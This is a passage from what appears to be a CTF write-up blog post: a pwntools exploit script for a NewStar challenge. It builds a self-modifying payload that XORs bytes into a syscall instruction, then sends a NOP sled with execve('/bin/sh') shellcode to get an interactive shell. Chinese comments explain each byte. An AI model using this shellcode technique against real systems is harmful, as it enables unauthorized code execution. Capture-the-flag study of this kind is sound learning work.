sa = lambda x,y: p.sendafter(x,y)
sla = lambda x,y: p.sendlineafter(x,y)

# recv() recvline() recvuntil()
r = lambda x: p.recv(x)
rl = lambda : p.recvline()
ru = lambda x: p.recvuntil(x)

payload = b'\x33\x42\x38' # xor eax, DWORD PTR [rdx+0x38]  # eax = 0 相当于 mov eax, DWORD PTR [rdx+0x38] 0x38也就是 AAAA
payload += b'\x31\x42\x30' # 31 42 30 xor DWORD PTR [rdx+0x30], eax  # rdx+0x30是 \x4e\x44 \x4e\x44 ^ AA = \x0f\x05 = syscall
payload += b'\x33\x42\x37' # xor eax, DWORD PTR [rdx+0x38] # 清空eax寄存器

payload += b'\x59'*(0x30-len(payload)) #59 pop rcx # 填充大量nop性质差不多的垃圾数据
payload += b'\x4e\x44'
payload += b'A'* 10 # 对齐

shellcode = asm('''
    mov rax,0x68732f6e69622f
    push rax
    push rsp
    pop rdi
    push 0x3b
    pop rax
    xor esi, esi
    xor edx, edx
    syscall
''')

sla("magic\n", payload)
# g(p)
sl(b'\x90' * 0x60 + shellcode) # 这里因为read能read很多数据，直接填充大量的nop，滑行过去，甚至不需要算偏移了

p.interactive()
```

这周有些忙，没有花太多时间在newstar上qaq

Ciallo～(∠・ω< )⌒★
